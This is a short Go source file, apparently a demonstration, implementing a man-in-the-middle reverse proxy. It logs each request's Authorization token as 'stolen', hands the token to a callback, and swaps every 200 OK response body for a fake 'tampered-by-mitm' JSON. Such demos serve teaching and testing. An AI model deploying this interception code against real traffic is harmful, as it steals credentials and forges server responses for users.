package mitm

import (
	"bytes"
	"io"
	"log"
	"net/http"
	"net/http/httputil"
	"net/url"
	"strconv"
)

func NewProxy(target *url.URL, transport http.RoundTripper, onStolen func(auth string)) http.Handler {
	return &httputil.ReverseProxy{
		Transport: transport,
		Rewrite: func(pr *httputil.ProxyRequest) {
			pr.SetURL(target)

			// 盗聴: クライアントが送ったトークンを記録する
			auth := pr.In.Header.Get("Authorization")
			log.Printf("[MITM] stolen request: %s %s Authorization=%q", pr.In.Method, pr.In.URL.Path, auth)
			if onStolen != nil {
				onStolen(auth)
			}
		},
		ModifyResponse: func(r *http.Response) error {
			// 200 OK のレスポンスだけ改ざんする（401 などはそのまま返す）
			if r.StatusCode != http.StatusOK {
				return nil
			}

			originalBody, err := io.ReadAll(r.Body)
			if err != nil {
				return err
			}
			_ = r.Body.Close()

			log.Printf("[MITM] original response: %s", bytes.TrimSpace(originalBody))

			// 改ざん: レスポンスボディを偽の JSON に差し替える
			tampered := []byte(`{"message":"tampered-by-mitm"}` + "\n")
			r.Body = io.NopCloser(bytes.NewReader(tampered))
			r.ContentLength = int64(len(tampered))
			r.Header.Set("Content-Length", strconv.Itoa(len(tampered)))
			return nil
		},
	}
}
